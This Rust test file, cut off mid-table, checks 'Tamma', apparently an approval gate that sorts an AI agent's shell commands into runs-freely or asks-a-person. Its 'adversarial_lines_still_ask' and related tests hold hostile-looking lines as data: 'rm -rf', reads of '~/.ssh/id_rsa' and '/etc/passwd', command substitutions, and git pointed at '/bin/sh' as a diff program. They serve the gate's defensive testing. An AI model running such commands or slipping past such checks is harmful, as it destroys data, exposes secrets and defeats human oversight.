//! Read-only shell chains at the default dial (75), through the whole approval policy: the
//! command map's parts, #315's read scope and the environment floor.
//!
//! The benchmark rows are the command lines the benchmark runs asked about: the eight runs
//! (v0.1.39–v0.1.44) with an event export, 119 tool-approval asks in all. The event store keeps
//! only a command's byte count, so each row is the line as the approval card showed it where a
//! UI capture kept it, and otherwise a line that gives the same audited parts
//! (`DECISION.AUDIT.MADE` `shape.parts`): the hash loop below, for one, is the shape of 13 of
//! the 26 `fs.read.outside` asks. Every row runs in a read-only turn (a
//! research, review or Orchestrator turn: `worktree_edits` off), the strictest turn a read
//! chain meets, with the project's test and lint commands confirmed on the check-command card.

#![allow(clippy::disallowed_types)]
#![allow(clippy::unwrap_used, clippy::expect_used)]

use std::path::{Path, PathBuf};
use std::sync::LazyLock;

use serde_json::json;
use tamma_decide::decision::{ActionShape, DecisionModule};
use tamma_decide::env_floor;
use tamma_providers::approvals::{
    AskReason, Baseline, ReadPolicy, SANDBOX_OFF_ACTION, SANDBOX_OFF_FLAG,
};
use tamma_providers::driver::ApprovalRequest;

/// Shared state root for this test binary (`env_floor::set_state_root` is process-wide). The
/// run's worktree and scratch folder live under it, as they do in Tamma's data home.
static STATE: LazyLock<PathBuf> = LazyLock::new(|| {
    let dir = tempfile::tempdir().unwrap().keep();
    let root = tamma_core::paths::canonicalize(&dir).unwrap();
    std::fs::write(root.join("tamma.db"), "sqlite").unwrap();
    env_floor::set_state_root(&root);
    // Git's settings here are the test's own, never those of whoever runs it.
    let global = root.join("gitconfig");
    std::fs::write(&global, "").unwrap();
    std::env::set_var("GIT_CONFIG_GLOBAL", &global);
    std::env::set_var("GIT_CONFIG_NOSYSTEM", "1");
    root
});

/// A project checkout outside the state root and the run's worktree of it inside.
struct Run {
    _project_dir: tempfile::TempDir,
    project: PathBuf,
    worktree: PathBuf,
    scratch: PathBuf,
    /// The run's first commit and its head (`HEAD`).
    first: String,
    base: String,
}

fn git(dir: &Path, args: &[&str]) -> String {
    let out = std::process::Command::new("git")
        .args(["-c", "user.email=t@e", "-c", "user.name=t"])
        .args(args)
        .current_dir(dir)
        .output()
        .unwrap();
    assert!(out.status.success(), "git {args:?}: {out:?}");
    String::from_utf8(out.stdout).unwrap()
}

impl Run {
    fn new(name: &str) -> Self {
        // Before the first git command.
        LazyLock::force(&STATE);
        let project_dir = tempfile::tempdir().unwrap();
        let project = tamma_core::paths::canonicalize(project_dir.path()).unwrap();
        for d in ["src", "test", "lib"] {
            std::fs::create_dir_all(project.join(d)).unwrap();
        }
        std::fs::write(
            project.join("package.json"),
            r#"{"scripts":{"test":"node --test","lint":"node --check src/ops.js"}}"#,
        )
        .unwrap();
        for f in [
            "README.md",
            "SPEC.md",
            "CONTRIBUTING.md",
            "wrangler.toml",
            "src/engine.js",
            "src/ops.js",
            "src/time.js",
            "test/a.test.js",
            "test/b.test.js",
        ] {
            std::fs::write(project.join(f), "x\n").unwrap();
        }
        git(&project, &["init", "-q", "-b", "main"]);
        git(&project, &["add", "-A"]);
        git(&project, &["commit", "-qm", "base"]);
        let first = git(&project, &["rev-parse", "HEAD"]).trim().to_owned();
        std::fs::write(project.join("src/ops.js"), "y\n").unwrap();
        git(&project, &["commit", "-qam", "second"]);
        let base = git(&project, &["rev-parse", "HEAD"]).trim().to_owned();
        let worktree = STATE.join("worktrees").join(name);
        let scratch = STATE.join("worktrees").join("scratch").join(name);
        std::fs::create_dir_all(&scratch).unwrap();
        std::fs::write(scratch.join("out.txt"), "ok\n").unwrap();
        std::fs::create_dir_all(worktree.parent().unwrap()).unwrap();
        git(
            &project,
            &[
                "worktree",
                "add",
                "-q",
                "-b",
                name,
                worktree.to_str().unwrap(),
            ],
        );
        Self {
            _project_dir: project_dir,
            project,
            worktree,
            scratch,
            first,
            base,
        }
    }

    /// A read-only turn's policy (`worktree_edits` off) at dial 75 with `commands` confirmed.
    fn policy(&self, commands: &[&[&str]]) -> ReadPolicy {
        ReadPolicy {
            dial: 75,
            worktree_edits: false,
            commands: commands
                .iter()
                .map(|c| c.iter().map(|w| (*w).to_owned()).collect())
                .collect(),
            scratch_dir: Some(self.scratch.clone()),
            project_root: Some(self.project.clone()),
            read_roots: vec![self.project.clone()],
            revisions: vec![self.first.clone(), self.base.clone()],
            ..Default::default()
        }
    }

    /// Paths are written with `/`, as Git Bash takes them on Windows too: some lines leave
    /// them unquoted, where bash reads a `\` as an escape.
    fn fill(&self, line: &str) -> String {
        let sh = |p: &Path| p.to_str().unwrap().replace('\\', "/");
        line.replace("{WT}", &sh(&self.worktree))
            .replace("{PROJ}", &sh(&self.project))
            .replace("{TMP}", &sh(&self.scratch))
            .replace("{FIRST}", &self.first)
            .replace(
                "{NAME}",
                self.worktree.file_name().unwrap().to_str().unwrap(),
            )
            .replace("{SHA8}", &self.base[..8])
            .replace("{SHA}", &self.base)
    }

    /// The primary action and whether the request asks a person at dial 75.
    fn decide(&self, policy: &ReadPolicy, req: &ApprovalRequest) -> (String, bool) {
        let d = policy.classify_decision("", "", Some(&self.worktree), req);
        let asks = !DecisionModule::with_rules(75).decide(&d).is_proceed();
        assert_eq!(
            asks,
            !policy.allows(Some(&self.worktree), req),
            "decide and allows disagree"
        );
        (d.action.primary.action_id, asks)
    }
}

fn bash(command: &str) -> ApprovalRequest {
    ApprovalRequest {
        request_id: "chain".into(),
        tool_name: "Bash".into(),
        input: json!({ "command": command }),
        tool_use_id: None,
        suggestions: None,
        tool_set: None,
    }
}

const CHECKS: &[&[&str]] = &[&["npm", "run", "test"], &["npm", "run", "lint"]];

/// Whether the verified sandbox spares the confirmed check's redirect into the run's scratch
/// folder from the write-then-read floor: only where that sandbox is proven to keep a link the
/// check makes from leading a later read out of the run (the matcher's `check_in_run`).
const SANDBOX_SPARES_CHECK_REDIRECT: bool = cfg!(any(target_os = "macos", target_os = "linux"));

static RUN: LazyLock<Run> = LazyLock::new(|| Run::new("chains"));

/// Asserts every row: (line, primary action, asks at 75).
fn table(run: &Run, policy: &ReadPolicy, rows: &[(&str, &str, bool)]) {
    let mut wrong = Vec::new();
    for (line, action, asks) in rows {
        let (got, got_asks) = run.decide(policy, &bash(&run.fill(line)));
        if got != *action || got_asks != *asks {
            wrong.push(format!(
                "{line}\n  want {action} asks={asks}, got {got} asks={got_asks}"
            ));
        }
    }
    assert!(wrong.is_empty(), "\n{}", wrong.join("\n"));
}

/// A process substitution's pipe is no path on any platform (on Linux `/dev/fd` is a link into
/// `/proc`), while a descriptor path the line spells itself is still a read outside the run.
#[test]
fn a_spelled_descriptor_path_asks_beside_a_process_substitution() {
    let run = &*RUN;
    let policy = run.policy(CHECKS);
    for line in [
        "diff <(cat package.json) /dev/fd/63",
        "diff <(cat package.json) /proc/self/fd/63",
        "cat /dev/fd/63",
        "diff <(cat package.json) /dev/fd/tamma-process-pipe",
    ] {
        let (action, asks) = run.decide(&policy, &bash(&run.fill(line)));
        assert!(asks, "{line}: {action}");
    }
}

/// Read-only chains from the benchmark runs: none asks at 75.
#[test]
fn benchmark_read_chains_run_without_asking() {
    let run = &*RUN;
    table(
        run,
        &run.policy(CHECKS),
        &[
            // The live v0.1.44 run's line, approved by hand one at a time before this fix:
            // `git diff <base>` with no external diff configured asked for
            // `--no-ext-diff --no-textconv` it did not need.
            (
                "cd '{WT}' && cat package.json; command -v wrangler || echo \"no wrangler\"; \
                 ls node_modules/.bin 2>/dev/null | head; \
                 git diff {SHA} --stat -- package.json wrangler.toml; ls; \
                 grep -n -i \"deploy\" CONTRIBUTING.md README.md 2>/dev/null | head",
                "fs.read.toolchain",
                false,
            ),
            // Approval cards captured in the runs' UI trees.
            (
                "ls; cat package.json; ls src test* 2>/dev/null | head -50; wc -l CONTRIBUTING.md SPEC.md",
                "fs.read",
                false,
            ),
            ("ls -la; git log --oneline | head", "fs.read", false),
            ("pwd; ls -la; git log --oneline | head", "fs.read", false),
            ("git ls-files", "git.read", false),
            (
                "ls; cat package.json; wc -l *.md src/* lib/* 2>/dev/null | tail -30",
                "fs.read",
                false,
            ),
            (
                "sed -n 420,500p src/engine.js; sed -n 120,180p src/ops.js",
                "fs.read",
                false,
            ),
            (
                "git show --stat HEAD | tail -15; git status --short | head",
                "fs.read",
                false,
            ),
            ("ls src test lib; cat package.json", "fs.read", false),
            (
                "ls; cat CONTRIBUTING.md 2>/dev/null | head -60; cat package.json; ls src lib test 2>/dev/null",
                "fs.read",
                false,
            ),
            (
                "wc -l src/*.js; cat src/time.js; grep -n \"export\" src/time.js",
                "fs.read",
                false,
            ),
            // The test-file hash the agents take to show tests were kept (13 of 26
            // `fs.read.outside` asks): `printf` in the loop body dropped the loop's binding,
            // so `cat "$f"` read as a path Tamma could not place.
            (
                "for f in test/a.test.js test/b.test.js; do printf '%s\\n' \"$f\"; cat \"$f\"; done | shasum",
                "fs.read",
                false,
            ),
            (
                "cd '{WT}' && for f in test/a.test.js test/b.test.js; do printf '== %s\\n' \"$f\"; \
                 cat \"$f\"; done | shasum -a 256; git diff {SHA} --stat; npm run test 2>&1 | tail -3",
                "test.run",
                false,
            ),
            // A group or subshell piped on: the floor read it as unresolved (101).
            (
                "{ cat test/a.test.js; cat test/b.test.js; } | shasum",
                "fs.read",
                false,
            ),
            (
                "( cat test/a.test.js; cat test/b.test.js ) | shasum",
                "fs.read",
                false,
            ),
            // The run's base commit and HEAD's own history.
            (
                "git diff {SHA} -- package.json wrangler.toml",
                "fs.read",
                false,
            ),
            ("git show --stat {SHA}", "fs.read", false),
            ("git diff HEAD~1 --stat", "git.read", false),
            ("git log --oneline -5 HEAD~1..HEAD", "git.read", false),
            // `date` had no map entry (ACTION.MISSING).
            ("date +%s", "fs.read", false),
            ("date -u +%Y-%m-%dT%H:%M:%SZ >/dev/null", "fs.read", false),
            // Confirmed checks.
            ("npm run lint 2>&1 | tail -20", "test.run", false),
            (
                "npm test 2>&1 | tail -5; npm run lint 2>&1 | tail -5",
                "test.run",
                false,
            ),
            // Version queries, the project root and the run's scratch folder.
            ("node --version", "fs.read.toolchain", false),
            ("ls {PROJ}; cat {PROJ}/package.json", "fs.read", false),
            ("ls {TMP}; cat {TMP}/out.txt", "fs.read", false),
            (
                "find . -name '*.js' -not -path './node_modules/*' | head",
                "fs.read",
                false,
            ),
            (
                "ls 2>/dev/null; cat package.json 2>&1 >/dev/null",
                "fs.read",
                false,
            ),
        ],
    );
}

/// Lines that are not reads, or that Tamma cannot read with certainty: each still asks.
#[test]
fn adversarial_lines_still_ask() {
    let run = &*RUN;
    table(
        run,
        &run.policy(CHECKS),
        &[
            (
                "ls; cat package.json; grep -n test README.md; rm -rf x",
                "fs.delete.untracked",
                true,
            ),
            // Substitutions: the value is unknown, so what `cat` reads is too: a read outside.
            ("cat $(echo package.json)", "fs.read.outside", true),
            ("cat `echo package.json`", "fs.read.outside", true),
            (
                "cat package.json; echo $(rm -rf x)",
                "fs.delete.untracked",
                true,
            ),
            // `find` that runs or deletes.
            ("find . -name '*.js' -exec cat {} \\;", "shell.opaque", true),
            (
                "find . -name '*.js' -execdir cat {} +",
                "shell.opaque",
                true,
            ),
            ("find . -name '*.js' -ok cat {} \\;", "shell.opaque", true),
            ("find . -name '*.tmp' -delete", "shell.run", true),
            // Output to a file.
            ("cat package.json > out.txt", "fs.write", true),
            ("cat package.json >> out.txt", "fs.write", true),
            ("cat package.json | tee out.txt", "fs.write", true),
            // External diff programs.
            ("git diff --ext-diff {SHA}", "shell.run", true),
            (
                "git -c diff.external=/bin/sh diff {SHA}",
                "fs.write.git_hooks",
                true,
            ),
            // An assignment before a command.
            ("FOO=1 cat package.json", "shell.run", true),
            (
                "GIT_EXTERNAL_DIFF=/bin/sh git diff {SHA}",
                "fs.write.git_hooks",
                true,
            ),
            // `cd` out of the worktree.
            ("cd /tmp && cat package.json", "fs.read.outside", true),
            ("cd .. && ls", "shell.run", true),
            // A `cd` inside a subshell does not move what follows it.
            ("(cd src); cat ../README.md", "fs.read.outside", true),
            // Here-documents that run code, write, or substitute.
            (
                "python3 - <<'EOF'\nprint(open('package.json').read())\nEOF",
                "shell.run.local",
                true,
            ),
            ("cat > notes.txt <<'EOF'\nhello\nEOF", "fs.write", true),
            ("cat <<EOF\n$(rm -rf x)\nEOF", "fs.delete.untracked", true),
            // Process substitution is read: each `<(…)` is a part. `diff` reads the pipes it is
            // handed (`/dev/fd/63`), which carry only what the parts read (gridcalc v0.1.54 ask 8),
            // so the line is the parts' reads and runs.
            (
                "diff <(cat package.json) <(cat README.md)",
                "fs.read",
                false,
            ),
            (
                "diff <(cat package.json) <(cat ~/.ssh/id_rsa)",
                "fs.read.secrets",
                true,
            ),
            // `printf -v` does set the loop variable: its value is unknown.
            (
                "for f in a b; do printf -v f '%s' /etc/passwd; cat \"$f\"; done",
                "fs.read.outside",
                true,
            ),
            // `printf -v` itself has no map form.
            ("printf -v x '%s' a", "shell.run", true),
            // A background job's assignment stays in its subshell, but which value `$x` holds
            // when `cat` runs is not known.
            (
                "x=/etc/passwd; x=package.json & cat $x",
                "fs.read.outside",
                true,
            ),
            // Arithmetic over numbers is a number.
            ("echo $((1+2))", "fs.read", false),
            // A ref name names whatever it points at when git runs, not the run's history: it
            // asks, as before #665 (#609, `run_access`); the run's commits by id or from `HEAD`
            // are reads. A check with extra arguments still asks.
            ("git log --oneline -5 main", "git.read", true),
            ("npm run lint -- --fix", "shell.run.local", true),
            // H17: code ran, then a file is read: the code may have made it a link.
            (
                "npm test > {TMP}/out.txt 2>&1; grep -c ok {TMP}/out.txt",
                "shell.run",
                true,
            ),
        ],
    );
}

/// Where the flattened reading of a line is not what the shell runs, the floor keeps its ask:
/// a `cd` inside a subshell does not move the commands after it, and a heredoc a program reads
/// is code (#353).
#[test]
fn the_flat_reading_keeps_the_ask_where_it_differs() {
    let run = &*RUN;
    let policy = run.policy(CHECKS);
    for line in [
        // Flattened, this reads `src/../package.json`; the shell reads `../package.json`.
        "(cd src); cat ../package.json",
        "(cd src) && cat ../package.json",
        "sh <<'EOF'\necho hi\nEOF",
        "{ cat package.json; sh; } <<'EOF'\necho hi\nEOF",
    ] {
        let (action, asks) = run.decide(&policy, &bash(line));
        assert!(asks, "{line}: {action}");
    }
    // The floor itself is not fooled either (a Tamma AI step checks it on its own): the shell
    // reads `../package.json` in Tamma's data folder, not the worktree's `package.json`. The
    // flattened text reads the latter; the original text's path is what holds.
    for line in [
        "(cd src) && cat ../package.json",
        "{ cd src; } && cat ../package.json",
        "(cd src) && ls ..",
    ] {
        assert!(
            policy.floor_holds(Some(&run.worktree), &bash(line)),
            "{line}"
        );
    }
}

/// A diff of the run's commits needs no flags while git here starts no program, and asks when
/// the same line, or the environment, sets one up first. Checked in a turn that may edit the
/// worktree, so only the diff program makes it ask.
#[test]
fn a_diff_program_set_up_in_the_same_line_asks() {
    let run = Run::new("planted");
    let edits = ReadPolicy {
        worktree_edits: true,
        ..run.policy(CHECKS)
    };
    table(
        &run,
        &edits,
        &[
            ("git diff {FIRST} {SHA}", "fs.read", false),
            ("git log --oneline {FIRST}..{SHA}", "fs.read", false),
        ],
    );
    for line in [
        "git config diff.external /bin/false; git diff {FIRST} {SHA}",
        "git config diff.external /bin/false && git diff --stat {FIRST} {SHA}",
        "echo '*.js diff=js' > .gitattributes; git config diff.js.textconv cat; git diff {FIRST} {SHA}",
        "git -c diff.external=/bin/false diff {FIRST} {SHA}",
        "git diff --ext-diff {FIRST} {SHA}",
        "git diff --textconv {FIRST} {SHA}",
        "git diff --output=out.txt {FIRST} {SHA}",
        "GIT_EXTERNAL_DIFF=/bin/false git diff {FIRST} {SHA}",
        "export GIT_EXTERNAL_DIFF=/bin/false; git diff {FIRST} {SHA}",
    ] {
        let line = run.fill(line);
        let (action, asks) = run.decide(&edits, &bash(&line));
        assert!(asks, "{line}: {action}");
    }
}

/// When git cannot read the repository's config, it cannot say which programs it would start:
/// every diff, log and show asks, with or without the flags.
#[test]
fn an_unreadable_git_config_makes_every_git_read_ask() {
    let run = Run::new("corrupt");
    let policy = run.policy(CHECKS);
    let lines = [
        "git diff",
        "git diff --stat",
        "git diff {FIRST} {SHA}",
        "git diff --no-ext-diff --no-textconv {FIRST} {SHA}",
        "git log --oneline {FIRST}..{SHA}",
        "git log --no-ext-diff --no-textconv --oneline {FIRST}..{SHA}",
        "git show HEAD",
        "git show --no-ext-diff --no-textconv {SHA}",
    ];
    // Each runs while the config reads.
    for line in &lines[..2] {
        assert!(!run.decide(&policy, &bash(&run.fill(line))).1, "{line}");
    }
    std::fs::write(run.project.join(".git/config"), "[core\n\tbroken").unwrap();
    for line in lines {
        let line = run.fill(line);
        let (action, asks) = run.decide(&policy, &bash(&line));
        assert!(asks, "{line}: {action}");
    }
}

/// The line that asked in the first benchmark run to reach done (v0.1.44 gridcalc-sort), in the
/// run's own worktree with a full commit id. `git checkout`/`git switch` to an existing branch
/// or commit is `git.switch.ref` (20): the run's worktree is its own disposable copy, so
/// in a turn that may edit it, nothing on the line asks. (Commits left on a detached `HEAD` are
/// the merge step's to catch: it lands only what is on the run's branch.) A read-only turn
/// changes no files, so there it asks like any edit; so does the same checkout anywhere but the
/// run's worktree, and the checkouts that throw work away or move a branch.
#[test]
fn a_checkout_in_the_runs_worktree_runs_without_asking() {
    let run = Run::new("gridcalc");
    assert_eq!(run.first.len(), 40);
    let edits = ReadPolicy {
        worktree_edits: true,
        ..run.policy(CHECKS)
    };
    let line = "cd {WT}; git status --short | head -3; git checkout -q --detach {FIRST}; \
                npm run lint | tail -5";
    let req = bash(&run.fill(line));
    let d = edits.classify_decision("", "", Some(&run.worktree), &req);
    let parts: Vec<(&str, &str)> = d
        .action
        .parts
        .iter()
        .map(|p| (p.command.as_str(), p.action_id.as_str()))
        .collect();
    assert!(parts.contains(&("git", "git.switch.ref")), "{parts:?}");
    assert!(!run.decide(&edits, &req).1, "{parts:?}");
    table(
        &run,
        &edits,
        &[
            ("git checkout -q --detach {FIRST}", "git.switch.ref", false),
            ("git checkout --detach {SHA}", "git.switch.ref", false),
            ("git checkout --detach {NAME}", "git.switch.ref", false),
            ("git switch --detach {FIRST}", "git.switch.ref", false),
            ("git switch -q {NAME}", "git.switch.ref", false),
            ("git checkout -", "git.switch.ref", false),
            ("git checkout -q -", "git.switch.ref", false),
            ("git switch -", "git.switch.ref", false),
        ],
    );
    // Anywhere but the run's worktree: the person's own checkout of the project.
    for line in [
        "cd {PROJ} && git checkout -q --detach {FIRST}",
        "git -C {PROJ} checkout --detach {FIRST}",
        "cd {PROJ} && git switch --detach {FIRST}",
        "cd {PROJ} && git switch main",
        "cd {PROJ} && git switch -",
    ] {
        let line = run.fill(line);
        let (action, asks) = run.decide(&edits, &bash(&line));
        assert!(asks, "{line}: {action}");
    }
    // Checkouts that throw work away, restore files, merge or move a branch keep their own
    // actions. One word after `checkout` may be a ref or a path, so it is never a move.
    for line in [
        "git checkout {FIRST}",
        "git checkout -q {FIRST}",
        "git checkout {NAME}",
        "git checkout main",
        "git checkout -f {FIRST}",
        "git checkout --force {NAME}",
        "git switch --discard-changes {NAME}",
        "git checkout -- src/ops.js",
        "git checkout src/ops.js",
        "git checkout .",
        "git checkout {FIRST} src/ops.js",
        "git checkout - src/ops.js",
        "git checkout --detach src/ops.js src/time.js",
        "git checkout -B {NAME}",
        "git checkout -m {NAME}",
        "git checkout --merge {NAME}",
        "git switch -m {NAME}",
        "git switch --merge {NAME}",
    ] {
        let line = run.fill(line);
        let (action, _) = run.decide(&edits, &bash(&line));
        assert_ne!(action, "git.switch.ref", "{line}");
    }
    // `-C` and `--force-create` reset a branch that may exist, as `checkout -B` does: they ask.
    for line in ["git switch -C {NAME}", "git switch --force-create {NAME}"] {
        let line = run.fill(line);
        let (action, asks) = run.decide(&edits, &bash(&line));
        assert!(asks, "{line}: {action}");
        assert_ne!(action, "git.branch.create", "{line}");
    }
    // `-b` and `-c` make a branch: their own action, at its own level.
    table(
        &run,
        &edits,
        &[
            ("git checkout -b fix/x", "git.branch.create", false),
            ("git switch -c fix/y", "git.branch.create", false),
        ],
    );
    // A read-only turn changes no files.
    let (action, asks) = run.decide(&run.policy(CHECKS), &req);
    assert!(asks, "{action}");
}

/// A tracked file deleted from the run's worktree: `git checkout <it>` brings it back from the
/// index, so a one-word checkout is never a move, whatever the word names on disk.
#[test]
fn a_checkout_of_a_deleted_tracked_file_is_not_a_move() {
    let run = Run::new("gridgone");
    for f in ["README.md", "src/engine.js"] {
        std::fs::remove_file(run.worktree.join(f)).unwrap();
    }
    std::fs::remove_dir_all(run.worktree.join("test")).unwrap();
    let edits = ReadPolicy {
        worktree_edits: true,
        ..run.policy(CHECKS)
    };
    for line in [
        "git checkout README.md",
        "git checkout test",
        "git checkout test/a.test.js",
        "git checkout src/engine.js",
        "git -C src checkout engine.js",
        "cd {WT}/src && git checkout engine.js",
        "git checkout -q README.md",
        "git checkout --quiet test",
    ] {
        let line = run.fill(line);
        let (action, asks) = run.decide(&edits, &bash(&line));
        assert_ne!(action, "git.switch.ref", "{line}");
        assert!(asks, "{line}: {action}");
    }
}

/// When the run works in the person's own checkout (no linked worktree), moving HEAD moves
/// their checkout: every move asks.
#[test]
fn a_move_in_the_persons_own_checkout_asks() {
    let run = Run::new("gridown");
    let edits = ReadPolicy {
        worktree_edits: true,
        read_roots: Vec::new(),
        ..run.policy(CHECKS)
    };
    for line in [
        "git switch {NAME}",
        "git switch -",
        "git checkout -",
        "git checkout --detach {FIRST}",
        "git switch --detach {FIRST}",
    ] {
        let line = run.fill(line);
        let req = bash(&line);
        let d = edits.classify_decision("", "", Some(&run.project), &req);
        let asks = !DecisionModule::with_rules(75).decide(&d).is_proceed();
        assert!(asks, "{line}: {}", d.action.primary.action_id);
        // The same line in the run's worktree is a move that runs.
        let (action, asks) = run.decide(&edits, &req);
        assert_eq!((action.as_str(), asks), ("git.switch.ref", false), "{line}");
    }
    // The person's checkout may itself be a linked worktree (tools that keep one per task).
    // Run there, with it as the project, every move still asks.
    let own_dir = tempfile::tempdir().unwrap();
    let own = tamma_core::paths::canonicalize(own_dir.path())
        .unwrap()
        .join("own");
    git(
        &run.project,
        &["worktree", "add", "-q", "-b", "own", own.to_str().unwrap()],
    );
    let own = tamma_core::paths::canonicalize(&own).unwrap();
    // A real folder inside it, so the run root is found from there, not walked up to from a
    // missing path.
    let own_src = own.join("src");
    std::fs::create_dir_all(&own_src).unwrap();
    let in_own = ReadPolicy {
        project_root: Some(own.clone()),
        ..edits.clone()
    };
    // A run in another linked worktree of the same repository still moves without asking.
    let d = in_own.classify_decision("", "", Some(&run.worktree), &bash("git switch main"));
    assert_eq!(d.action.primary.action_id, "git.switch.ref");
    assert!(
        DecisionModule::with_rules(75).decide(&d).is_proceed(),
        "a run in its own worktree asked with a linked-worktree project root"
    );
    for line in [
        "git switch main",
        "git switch -",
        "git checkout -",
        "git checkout --detach {FIRST}",
        "git switch --detach {FIRST}",
    ] {
        let line = run.fill(line);
        // Rooted at the checkout or at a folder inside it.
        for root in [own.clone(), own_src.clone()] {
            let d = in_own.classify_decision("", "", Some(&root), &bash(&line));
            let asks = !DecisionModule::with_rules(75).decide(&d).is_proceed();
            assert!(asks, "{line} in {root:?}: {}", d.action.primary.action_id);
        }
    }
}

/// A check command nobody confirmed still asks.
#[test]
fn an_unconfirmed_lint_command_asks() {
    let run = &*RUN;
    table(
        run,
        &run.policy(&[&["npm", "run", "test"]]),
        &[
            ("npm run test 2>&1 | tail -20", "test.run", false),
            ("npm run lint 2>&1 | tail -20", "shell.run.local", true),
        ],
    );
}

/// With an external diff or text conversion program configured, a diff of the run's commits
/// asks unless it turns them off.
#[test]
fn a_configured_diff_program_needs_the_flags() {
    let run = Run::new("ext-diff");
    git(&run.worktree, &["config", "diff.external", "/bin/false"]);
    table(
        &run,
        &run.policy(CHECKS),
        &[
            ("git diff {SHA} --stat", "git.read", true),
            ("git show --stat {SHA}", "shell.run", true),
            (
                "git diff --no-ext-diff --no-textconv {SHA} --stat",
                "fs.read",
                false,
            ),
        ],
    );
    let conv = Run::new("textconv");
    std::fs::write(conv.worktree.join(".gitattributes"), "*.js diff=js\n").unwrap();
    git(&conv.worktree, &["config", "diff.js.textconv", "/bin/cat"]);
    table(
        &conv,
        &conv.policy(CHECKS),
        &[
            ("git diff {SHA} -- src/ops.js", "shell.run", true),
            (
                "git diff --no-ext-diff --no-textconv {SHA} -- src/ops.js",
                "fs.read",
                false,
            ),
        ],
    );
}

/// TAM-96 (overriding #476): Tamma strips `dangerouslyDisableSandbox` and never honours it,
/// so a read chain carrying the flag classifies as `fs.read` and runs at dial 75.
#[test]
fn a_read_chain_with_unhonoured_sandbox_off_runs_as_fs_read() {
    let run = &*RUN;
    let req = ApprovalRequest {
        input: json!({ "command": "ls; cat package.json", SANDBOX_OFF_FLAG: true }),
        ..bash("")
    };
    let (action, asks) = run.decide(&run.policy(CHECKS), &req);
    assert_eq!(action, "fs.read");
    assert_ne!(action, SANDBOX_OFF_ACTION);
    assert!(!asks);
}

/// A shell request the reader did not read keeps the part that made it so in its audit
/// shape, so the event names what needs a parser fix: a heredoc whose end line has a carriage
/// return is `shell.opaque` with an `<unread>` part. An `unknown` decision with parts keeps
/// them the same way.
#[test]
fn an_unread_shell_request_keeps_its_part_in_the_audit_shape() {
    let run = &*RUN;
    let req = bash("cat > a.txt <<'EOF'\nx\nEOF\r\nls\nEOF");
    let d = run
        .policy(CHECKS)
        .classify_decision("", "", Some(&run.worktree), &req);
    assert_eq!(d.action.primary.action_id, "shell.opaque");
    let commands = |shape: &ActionShape| -> Vec<String> {
        shape.parts.iter().map(|p| p.command.clone()).collect()
    };
    let shape = ActionShape::for_action("shell.opaque", &d.action.parts).unwrap();
    assert_eq!(commands(&shape), ["<unread>"]);
    let shape = ActionShape::for_action("unknown", &d.action.parts).unwrap();
    assert_eq!(shape.app, "unknown");
    assert_eq!(commands(&shape), ["<unread>"]);
    assert!(ActionShape::for_action("unknown", &[]).is_none());
}

/// The three v0.1.44 gridcalc-sort lines that ran `npm run lint` as an unconfirmed command
/// (`shell.run.local`), as the approval cards showed them. That run's `confirmed_commands`
/// held only `npm run test`: the check-command card offered no lint command, so lint ran as
/// the confirmed check only in turns that may edit (as the project's pinned lint script) and
/// not in read-only ones once the worktree had changes. A command the person confirmed is the
/// check in every turn of the run; one nobody confirmed asks; and a confirmation counts only
/// in the run's own worktree, never in another project's folder.
#[test]
fn a_confirmed_lint_command_is_the_check_in_every_turn() {
    let run = Run::new("gridlint");
    let lines = [
        "git status --short; git log --oneline -1; npm test 2>&1 | tail -12; \
         npm run lint 2>&1 | tail -3; grep -rn \"console\\.\\|logger\\|trace\" src | head",
        "npm test 2>&1 | grep -E \"^✖|^ℹ (tests|pass|fail)|EPERM\" | sort -u; \
         npm run lint 2>&1 | tail -1; git ls-files | grep -i json",
        "npm test 2>&1 | grep -E \"^ℹ (tests|pass|fail)|EPERM\" | sort -u; \
         npm run lint 2>&1 | tail -1; git diff --stat {FIRST}; git status --short; \
         grep -rn \"console\\.\\|debugger\\|TODO\\|XXX\" src/ops.js src/engine.js src/app.js | head",
    ];
    let lint = |policy: &ReadPolicy, line: &str| -> String {
        let d = policy.classify_decision("", "", Some(&run.worktree), &bash(line));
        d.action
            .parts
            .iter()
            .filter(|p| p.command == "npm" && p.subcommand.as_deref() == Some("run"))
            .map(|p| p.action_id.clone())
            .collect::<Vec<_>>()
            .join(",")
    };
    for edits in [false, true] {
        let confirmed = ReadPolicy {
            worktree_edits: edits,
            ..run.policy(CHECKS)
        };
        let test_only = ReadPolicy {
            worktree_edits: edits,
            ..run.policy(&[&["npm", "run", "test"]])
        };
        for line in lines {
            let line = run.fill(line);
            assert_eq!(lint(&confirmed, &line), "test.run", "edits={edits}: {line}");
            assert_eq!(
                lint(&test_only, &line),
                "shell.run.local",
                "edits={edits}: {line}"
            );
            let (action, asks) = run.decide(&test_only, &bash(&line));
            assert!(asks, "edits={edits}: {line}: {action}");
        }
        // Another project's folder: the same words are not this run's check there.
        let other = tempfile::tempdir().unwrap();
        std::fs::write(
            other.path().join("package.json"),
            r#"{"scripts":{"lint":"node x.js"}}"#,
        )
        .unwrap();
        let line = format!(
            "cd {} && npm run lint",
            other.path().display().to_string().replace('\\', "/")
        );
        assert_ne!(lint(&confirmed, &line), "test.run", "{line}");
        let (action, asks) = run.decide(&confirmed, &bash(&line));
        assert!(asks, "{line}: {action}");
    }
}

/// The v0.1.46 tabby-currency run's lines (coding turn unless marked). Before this change every
/// row here asked.
#[test]
fn tabby_currency_lines_map_to_their_actions() {
    let run = Run::new("tabby");
    let edits = ReadPolicy {
        worktree_edits: true,
        ..run.policy(CHECKS)
    };
    let sandboxed = ReadPolicy {
        sandbox_verified: true,
        ..edits.clone()
    };
    // The confirmed check's redirect into the scratch folder, then a read of it: inside the
    // verified sandbox a link the check's code makes cannot lead the read to a secret. That is
    // proven only for the macOS and Linux sandboxes; elsewhere the write-then-read floor stays.
    let (action, asks) = if SANDBOX_SPARES_CHECK_REDIRECT {
        ("test.run", false)
    } else {
        ("shell.run", true)
    };
    table(
        &run,
        &sandboxed,
        &[
            (
                "cd '{WT}' && npm test > \"$TMPDIR/x.txt\" 2>&1; grep -c ok \"$TMPDIR/x.txt\"",
                action,
                asks,
            ),
            (
                "cd '{WT}' && npm run lint > \"$TMPDIR/x.txt\" 2>&1; grep -c ok \"$TMPDIR/x.txt\"",
                action,
                asks,
            ),
        ],
    );
    table(
        &run,
        &edits,
        &[
            // Without the sandbox the write-then-read floor stays.
            (
                "cd '{WT}' && npm test > \"$TMPDIR/x.txt\" 2>&1; grep -c ok \"$TMPDIR/x.txt\"",
                "shell.run",
                true,
            ),
            // An assignment after the `&&` of a `cd` into an existing folder binds.
